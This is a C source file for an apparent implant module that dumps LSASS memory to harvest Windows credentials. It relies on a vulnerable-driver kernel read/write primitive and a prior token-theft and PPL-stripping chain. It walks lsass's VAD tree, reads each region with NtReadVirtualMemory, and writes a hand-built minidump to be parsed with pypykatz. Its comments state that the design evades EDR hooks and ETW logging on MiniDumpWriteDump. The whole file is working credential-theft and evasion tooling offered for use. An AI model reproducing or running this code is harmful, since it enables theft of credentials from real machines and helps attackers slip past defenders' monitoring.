#include "../../module_interface.h"
#include <bcrypt.h>
#include "../../elevation/byovd/byovd.h"
#include <winternl.h>
#include <tlhelp32.h>

// Kernel-assisted LSASS memory dump.
//
// Technique (no MiniDumpWriteDump, no MiniDumpWriteDump ETW provider):
//   - Kernel R/W (BYOVD) is used to locate lsass's EPROCESS and walk its VAD
//     tree, enumerating every committed usermode region.
//   - Each region is then READ with NtReadVirtualMemory on a handle opened to
//     lsass. This works because the kernel chain (byovd -> token steal -> PPL
//     strip) ran first, so lsass is openable.
//   - A valid MDMP file is built in-memory from those regions (header, stream
//     directory, SystemInfo, Memory64List) and written to disk once.
//
// What we avoid:
//   - MiniDumpWriteDump             (EDR inline hook + dedicated ETW provider)
//   - The "swap my CR3 and read via the driver" trick (broken on Win10 1607+:
//     writing DirectoryTableBase does not reload the current CPU's CR3, so the
//     read resolved through the implant's own page tables and produced junk).
//
// Requires byovd + token steal + PPL strip to have run first.

// Module info + cleanup are provided by byovd's exports — this file is compiled
// into byovd.dll, not a standalone module.

extern DRIVER_OPS* g_active_driver;

// ---- Minidump file format structures ----
// We construct just enough for pypykatz to parse: header, stream directory,
// SystemInfo, ModuleList, and Memory64List streams.

#define MINIDUMP_SIGNATURE 0x504D444D // 'MDMP'
#define MINIDUMP_VERSION   0xA793

// Stream types we emit
#define SystemInfoStream     7
#define ModuleListStream     4
#define Memory64ListStream   9

#pragma pack(push, 1)

typedef struct {
    DWORD  Signature;
    DWORD  Version;
    DWORD  NumberOfStreams;
    DWORD  StreamDirectoryRva;  // offset to MINIDUMP_DIRECTORY array
    DWORD  CheckSum;
    DWORD  TimeDateStamp;
    ULONG64 Flags;
} MDMP_HEADER;

typedef struct {
    DWORD  StreamType;
    DWORD  DataSize;
    DWORD  Rva;
} MDMP_DIRECTORY;

typedef struct {
    USHORT ProcessorArchitecture;  // 9 = AMD64
    USHORT ProcessorLevel;
    USHORT ProcessorRevision;
    UCHAR  NumberOfProcessors;
    UCHAR  ProductType;
    DWORD  MajorVersion;
    DWORD  MinorVersion;
    DWORD  BuildNumber;
    DWORD  PlatformId;            // 2 = VER_PLATFORM_WIN32_NT
    DWORD  CSDVersionRva;
    USHORT SuiteMask;
    USHORT Reserved2;
    // CPU_INFORMATION - 24 bytes
    BYTE   Cpu[24];
} MDMP_SYSTEM_INFO;

typedef struct {
    ULONG64 StartOfMemoryRange;
    ULONG64 DataSize;
} MDMP_MEMORY_DESCRIPTOR64;

typedef struct {
    ULONG64 NumberOfMemoryRanges;
    ULONG64 BaseRva;  // offset in file where first range's data starts
    // followed by MDMP_MEMORY_DESCRIPTOR64[NumberOfMemoryRanges]
} MDMP_MEMORY64_LIST_HEADER;

typedef struct {
    ULONG64 BaseOfImage;
    DWORD   SizeOfImage;
    DWORD   CheckSum;
    DWORD   TimeDateStamp;
    DWORD   ModuleNameRva;
    // VS_FIXEDFILEINFO
    BYTE    VersionInfo[52];
    // MINIDUMP_LOCATION_DESCRIPTOR CvRecord
    DWORD   CvRecordSize;
    DWORD   CvRecordRva;
    // MINIDUMP_LOCATION_DESCRIPTOR MiscRecord
    DWORD   MiscRecordSize;
    DWORD   MiscRecordRva;
    ULONG64 Reserved0;
    ULONG64 Reserved1;
} MDMP_MODULE;

#pragma pack(pop)

// ---- VAD (Virtual Address Descriptor) tree walking ----
// EPROCESS -> VadRoot -> balanced tree of _MMVAD nodes
// Each node describes a virtual memory region

// VAD offsets are version-dependent
static ULONG_PTR get_vad_root_offset(DWORD build) {
    if (build >= 22621) return 0x7D8;
    if (build >= 22000) return 0x7D8;
    if (build >= 19041) return 0x7D8;
    if (build >= 17763) return 0x658;
    return 0x658;
}

// _MMVAD offsets within the VAD node
// These point to the left/right children and the start/end VPN
static void get_vad_offsets(DWORD build, ULONG_PTR* left, ULONG_PTR* right,
                            ULONG_PTR* start_vpn, ULONG_PTR* end_vpn) {
    if (build >= 19041) {
        *left      = 0x00;  // VadNode.Left
        *right     = 0x08;  // VadNode.Right
        *start_vpn = 0x18;  // StartingVpn
        *end_vpn   = 0x20;  // EndingVpn
    } else {
        *left      = 0x00;
        *right     = 0x08;
        *start_vpn = 0x18;
        *end_vpn   = 0x20;
    }
}

// Memory region collected from VAD walk
typedef struct {
    ULONG_PTR start;
    ULONG_PTR size;
} MEM_REGION;

#define MAX_REGIONS 4096

typedef struct {
    MEM_REGION regions[MAX_REGIONS];
    DWORD      count;
} REGION_LIST;

// Recursive VAD tree walk via kernel R/W
static void walk_vad(ULONG_PTR node, REGION_LIST* list, DWORD build, int depth) {
    if (!node || depth > 40 || list->count >= MAX_REGIONS) return;

    ULONG_PTR off_left, off_right, off_start, off_end;
    get_vad_offsets(build, &off_left, &off_right, &off_start, &off_end);

    ULONG_PTR left_child = 0, right_child = 0;
    ULONG_PTR start_vpn = 0, end_vpn = 0;

    // Check each read — a failed read leaves the child/VPN at zero and we'd
    // silently terminate that subtree, producing an incomplete region list (M17).
    if (!g_active_driver->read(node + off_left,  &left_child, 8))  return;
    if (!g_active_driver->read(node + off_right, &right_child, 8)) return;
    if (!g_active_driver->read(node + off_start, &start_vpn,  4))  return;
    if (!g_active_driver->read(node + off_end,   &end_vpn,    4))  return;

    // VPN is in pages (4KB each)
    if (start_vpn > 0 && end_vpn >= start_vpn) {
        ULONG_PTR start_addr = start_vpn << 12;
        ULONG_PTR size = ((end_vpn - start_vpn) + 1) << 12;

        // Filter: only usermode regions, skip huge mappings (>64MB)
        if (start_addr < 0x7FFFFFFFFFFF && size <= 64 * 1024 * 1024) {
            list->regions[list->count].start = start_addr;
            list->regions[list->count].size  = size;
            list->count++;
        }
    }

    walk_vad(left_child, list, build, depth + 1);
    walk_vad(right_child, list, build, depth + 1);
}

// ---- Cross-process memory read ----
//
// The previous implementation swapped our process's DirectoryTableBase to
// lsass's CR3 and read through the driver. That NEVER worked on modern Windows
// (Win10 1607+): writing DTB doesn't reload the current CPU's CR3 until the
// next context switch INTO the process, so the driver's read resolved through
// the implant's own page tables and the "dump" was the implant's own memory —
// pypykatz found nothing. (M1)
//
// Correct, reliable approach: the kernel chain (byovd → token steal → PPL strip)
// runs before this module, so lsass is now openable. We OpenProcess it once and
// read each region with NtReadVirtualMemory. This still avoids MiniDumpWriteDump
// (and its dedicated ETW provider) — we build the MDMP by hand from regions.

static HANDLE g_lsass_handle = NULL;
static DWORD  g_lsass_pid_cached = 0;

// Folded into byovd.dll — g_active_driver resolves within the same image.
// Exposed as `run_module byovd dump [output_path]` from byovd's dispatch.

extern DRIVER_OPS* g_active_driver;

static BOOL read_process_memory_kernel(ULONG_PTR target_eprocess, ULONG_PTR address,
                                        PVOID buffer, DWORD size) {
    if (!g_active_driver) return FALSE;

    // Resolve lsass's PID from its EPROCESS via the kernel R/W primitive.
    DWORD pid = 0;
    ULONG_PTR pid_off = kern_get_eprocess_pid_offset();
    if (!g_active_driver->read(target_eprocess + pid_off, &pid, sizeof(pid)) || pid == 0)
        return FALSE;

    // Open (and cache) a handle to lsass. Works because PPL was stripped first.
    if (g_lsass_handle && g_lsass_pid_cached != pid) {
        CloseHandle(g_lsass_handle);
        g_lsass_handle = NULL;
    }
    if (!g_lsass_handle) {
        g_lsass_handle = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!g_lsass_handle) return FALSE;
        g_lsass_pid_cached = pid;
    }

    typedef NTSTATUS (NTAPI* NtReadVirtualMemory_t)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
    static NtReadVirtualMemory_t pNtReadVM = NULL;
    if (!pNtReadVM) {
        pNtReadVM = (NtReadVirtualMemory_t)GetProcAddress(GetModuleHandleA("ntdll.dll"),
                                                          "NtReadVirtualMemory");
        if (!pNtReadVM) return FALSE;
    }

    SIZE_T done = 0;
    NTSTATUS st = pNtReadVM(g_lsass_handle, (PVOID)address, buffer, size, &done);
    return (st >= 0 && done == size);
}

// Close the cached lsass handle. Call once the dump is complete.
static void close_lsass_handle(void) {
    if (g_lsass_handle) { CloseHandle(g_lsass_handle); g_lsass_handle = NULL; }
    g_lsass_pid_cached = 0;
}

static DWORD find_lsass_pid(void) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe = { 0 };
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(hSnap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "lsass.exe") == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return pid;
}

static DWORD get_os_build_local(void) {
    typedef NTSTATUS(WINAPI* RtlGetVersion_t)(OSVERSIONINFOW*);
    OSVERSIONINFOW os = { 0 };
    os.dwOSVersionInfoSize = sizeof(os);
    RtlGetVersion_t fn = (RtlGetVersion_t)(void*)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "RtlGetVersion");
    if (fn) fn(&os);
    return os.dwBuildNumber;
}

// ---- Dump construction ----

// Growable buffer for building the dump in memory
typedef struct {
    PBYTE  data;
    DWORD  size;
    DWORD  capacity;
} DUMP_BUF;

static BOOL buf_init(DUMP_BUF* b, DWORD initial) {
    b->data = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, initial);
    if (!b->data) return FALSE;
    b->size = 0;
    b->capacity = initial;
    return TRUE;
}

static BOOL buf_grow(DUMP_BUF* b, DWORD needed) {
    if (b->size + needed <= b->capacity) return TRUE;
    DWORD new_cap = b->capacity;
    while (new_cap < b->size + needed) new_cap *= 2;
    PBYTE tmp = (PBYTE)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, b->data, new_cap);
    if (!tmp) return FALSE;
    b->data = tmp;
    b->capacity = new_cap;
    return TRUE;
}

static DWORD buf_write(DUMP_BUF* b, PVOID data, DWORD size) {
    if (!buf_grow(b, size)) return 0;
    DWORD offset = b->size;
    memcpy(b->data + b->size, data, size);
    b->size += size;
    return offset;
}

static DWORD buf_reserve(DUMP_BUF* b, DWORD size) {
    if (!buf_grow(b, size)) return 0;
    DWORD offset = b->size;
    memset(b->data + b->size, 0, size);
    b->size += size;
    return offset;
}

// Folded into byovd.dll — called via `run_module byovd dump [output_path]`.
// Not a standalone module (g_active_driver resolves within the byovd image).
DWORD lsass_dump_run(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!g_active_driver) {
        const char* err = "no kernel R/W active - load byovd module first";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DWORD lsass_pid = find_lsass_pid();
    if (lsass_pid == 0) {
        const char* err = "lsass.exe not found";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    ULONG_PTR lsass_eprocess = kern_get_eprocess(lsass_pid);
    if (!lsass_eprocess) {
        const char* err = "failed to locate lsass EPROCESS";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DWORD build = get_os_build_local();

    // Walk lsass VAD tree to enumerate memory regions
    ULONG_PTR vad_root_offset = get_vad_root_offset(build);
    ULONG_PTR vad_root = 0;
    g_active_driver->read(lsass_eprocess + vad_root_offset, &vad_root, sizeof(vad_root));

    if (!vad_root) {
        const char* err = "failed to read VadRoot from lsass EPROCESS";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    REGION_LIST regions = { 0 };
    walk_vad(vad_root, &regions, build, 0);

    if (regions.count == 0) {
        const char* err = "no memory regions found in lsass VAD tree";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Build minidump in memory
    DUMP_BUF dump;
    if (!buf_init(&dump, 64 * 1024 * 1024)) {
        const char* err = "failed to allocate dump buffer";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // 1. Write header (will patch StreamDirectoryRva later)
    MDMP_HEADER hdr = { 0 };
    hdr.Signature = MINIDUMP_SIGNATURE;
    hdr.Version = MINIDUMP_VERSION | (0x0000 << 16);
    hdr.NumberOfStreams = 2; // SystemInfo + Memory64List
    hdr.Flags = 0x00000002; // MiniDumpWithFullMemory
    DWORD hdr_offset = buf_write(&dump, &hdr, sizeof(hdr));

    // 2. Stream directory
    DWORD dir_offset = buf_reserve(&dump, sizeof(MDMP_DIRECTORY) * 2);
    // Patch header with directory RVA
    ((MDMP_HEADER*)(dump.data + hdr_offset))->StreamDirectoryRva = dir_offset;

    // 3. SystemInfo stream
    DWORD sysinfo_offset = dump.size;
    MDMP_SYSTEM_INFO si = { 0 };
    si.ProcessorArchitecture = 9; // AMD64
    si.MajorVersion = 10;
    si.MinorVersion = 0;
    si.BuildNumber = (DWORD)build;
    si.PlatformId = 2; // VER_PLATFORM_WIN32_NT
    SYSTEM_INFO win_si;
    GetSystemInfo(&win_si);
    si.NumberOfProcessors = (UCHAR)win_si.dwNumberOfProcessors;
    buf_write(&dump, &si, sizeof(si));

    MDMP_DIRECTORY* dirs = (MDMP_DIRECTORY*)(dump.data + dir_offset);
    dirs[0].StreamType = SystemInfoStream;
    dirs[0].DataSize = sizeof(si);
    dirs[0].Rva = sysinfo_offset;

    // 4. Memory64List stream
    DWORD mem_list_offset = dump.size;
    MDMP_MEMORY64_LIST_HEADER mem_hdr = { 0 };
    mem_hdr.NumberOfMemoryRanges = 0; // will update
    DWORD mem_hdr_rva = buf_write(&dump, &mem_hdr, sizeof(mem_hdr));

    // Write descriptors for each region
    DWORD valid_regions = 0;
    for (DWORD i = 0; i < regions.count; i++) {
        MDMP_MEMORY_DESCRIPTOR64 desc;
        desc.StartOfMemoryRange = regions.regions[i].start;
        desc.DataSize = regions.regions[i].size;
        buf_write(&dump, &desc, sizeof(desc));
        valid_regions++;
    }

    // Record where memory data starts
    DWORD mem_data_offset = dump.size;

    // Update the header with final count and data offset
    MDMP_MEMORY64_LIST_HEADER* mem_hdr_ptr = (MDMP_MEMORY64_LIST_HEADER*)(dump.data + mem_hdr_rva);
    mem_hdr_ptr->NumberOfMemoryRanges = valid_regions;
    mem_hdr_ptr->BaseRva = mem_data_offset;

    dirs[1].StreamType = Memory64ListStream;
    dirs[1].DataSize = sizeof(MDMP_MEMORY64_LIST_HEADER) + valid_regions * sizeof(MDMP_MEMORY_DESCRIPTOR64);
    dirs[1].Rva = mem_list_offset;

    // 5. Read and append each memory region through kernel R/W
    DWORD regions_read = 0;
    DWORD regions_failed = 0;
    for (DWORD i = 0; i < valid_regions; i++) {
        ULONG_PTR addr = regions.regions[i].start;
        ULONG_PTR size = regions.regions[i].size;

        DWORD region_offset = buf_reserve(&dump, (DWORD)size);
        PBYTE dest = dump.data + region_offset;

        // Read in 4KB chunks (page-aligned)
        BOOL any_success = FALSE;
        for (ULONG_PTR off = 0; off < size; off += 4096) {
            DWORD chunk = (DWORD)min(4096, size - off);
            if (read_process_memory_kernel(lsass_eprocess, addr + off, dest + off, chunk))
                any_success = TRUE;
            // Failed pages stay zeroed (already HEAP_ZERO_MEMORY)
        }

        if (any_success) {
            regions_read++;
        } else {
            regions_failed++;
        }
    }

    // Determine output path
    char out_path[MAX_PATH];
    if (args && args_len > 0) {
        DWORD copy_len = min(args_len, sizeof(out_path) - 1);
        memcpy(out_path, args, copy_len);
        out_path[copy_len] = '\0';
    } else {
        GetTempPathA(sizeof(out_path), out_path);
        BYTE r[4];
        BCryptGenRandom(NULL, r, sizeof(r), BCRYPT_USE_SYSTEM_PREFERRED_RNG);
        char fname[32];
        wsprintfA(fname, "%02x%02x%02x%02x.dmp", r[0], r[1], r[2], r[3]);
        strcat(out_path, fname);
    }

    HANDLE hFile = CreateFileA(out_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        HeapFree(GetProcessHeap(), 0, dump.data);
        char err[256];
        int len = wsprintfA(err, "failed to create output file: %s", out_path);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DWORD written;
    WriteFile(hFile, dump.data, dump.size, &written, NULL);
    CloseHandle(hFile);
    HeapFree(GetProcessHeap(), 0, dump.data);
    close_lsass_handle();   // release the cached lsass handle

    char result[512];
    int len = wsprintfA(result,
        "kernel-assisted lsass dump complete\n"
        "  lsass PID:       %lu\n"
        "  regions found:   %lu\n"
        "  regions read:    %lu\n"
        "  regions failed:  %lu\n"
        "  dump size:       %lu bytes\n"
        "  output:          %s\n"
        "  parse with:      pypykatz minidump %s",
        lsass_pid, valid_regions, regions_read, regions_failed,
        written, out_path, out_path);

    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
